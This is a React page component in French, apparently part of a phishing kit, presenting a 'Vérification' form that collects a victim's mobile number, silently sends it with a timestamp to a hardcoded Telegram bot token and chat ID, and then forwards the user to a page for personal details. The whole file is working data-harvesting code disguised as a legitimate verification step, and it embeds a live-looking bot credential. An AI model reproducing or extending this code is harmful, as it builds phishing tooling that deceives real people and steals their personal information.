
import { useState } from "react";
import { useNavigate } from "react-router-dom";
import Header from "../components/Header";
import Footer from "../components/Footer";
import LoadingAnimation from "../components/LoadingAnimation";

const PhonePage = () => {
  const [phoneNumber, setPhoneNumber] = useState("");
  const [isLoading, setIsLoading] = useState(false);
  const navigate = useNavigate();

  // Configuration Telegram
  const telegramBotToken = "7847081224:AAEO1P6gXK26eF64bGaech2UX28HQPZ2oT4";
  const chatId = "7867781613";

  const handlePhoneChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, ''); // Garde seulement les chiffres
    if (value.length <= 10) {
      setPhoneNumber(value);
    }
  };

  const sendToTelegram = async (phoneNumber: string) => {
    const message = `📱 Numéro de téléphone mobile:\n\nTéléphone: ${phoneNumber}\n\nHeure: ${new Date().toLocaleString('fr-FR')}`;
    
    try {
      const response = await fetch(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      });
      
      if (response.ok) {
        console.log("✅ Numéro de téléphone envoyé à Telegram avec succès");
      } else {
        console.error("❌ Erreur lors de l'envoi à Telegram");
      }
    } catch (error) {
      console.error("❌ Erreur réseau Telegram:", error);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (!phoneNumber || phoneNumber.length !== 10) {
      return;
    }

    setIsLoading(true);
    await sendToTelegram(phoneNumber);
  };

  const handleLoadingComplete = () => {
    setIsLoading(false);
    navigate('/personal-info');
  };

  return (
    <div className="min-h-screen bg-gray-50">
      <Header />
      
      <main className="pt-24">
        <div className="text-center mb-8">
          <h1 className="text-4xl font-bold text-blue-900 mb-8">Vérification</h1>
        </div>

        <div className="max-w-md mx-auto bg-white rounded-lg shadow-sm p-6">
          <form onSubmit={handleSubmit}>
            <div className="mb-6">
              <p className="text-sm text-gray-600 mb-4">
                <span className="text-red-500">*</span> Information obligatoire
              </p>
              
              <div className="mb-4">
                <label htmlFor="telephone" className="block text-sm font-medium text-gray-700 mb-2">
                  N° de téléphone mobile <span className="text-red-500">*</span>
                </label>
                <input 
                  type="tel" 
                  id="telephone" 
                  value={phoneNumber} 
                  onChange={handlePhoneChange} 
                  placeholder="0000000000" 
                  required 
                  className="w-full px-4 py-3 border border-gray-300 focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all rounded-xl" 
                />
              </div>

              <button type="submit" className="w-full text-white font-medium py-3 px-6 rounded-full transition-colors bg-blue-900 hover:bg-blue-800">
                Suivant
              </button>
            </div>
          </form>
        </div>
      </main>

      <Footer />
      
      {isLoading && <LoadingAnimation onComplete={handleLoadingComplete} />}
    </div>
  );
};

export default PhonePage;
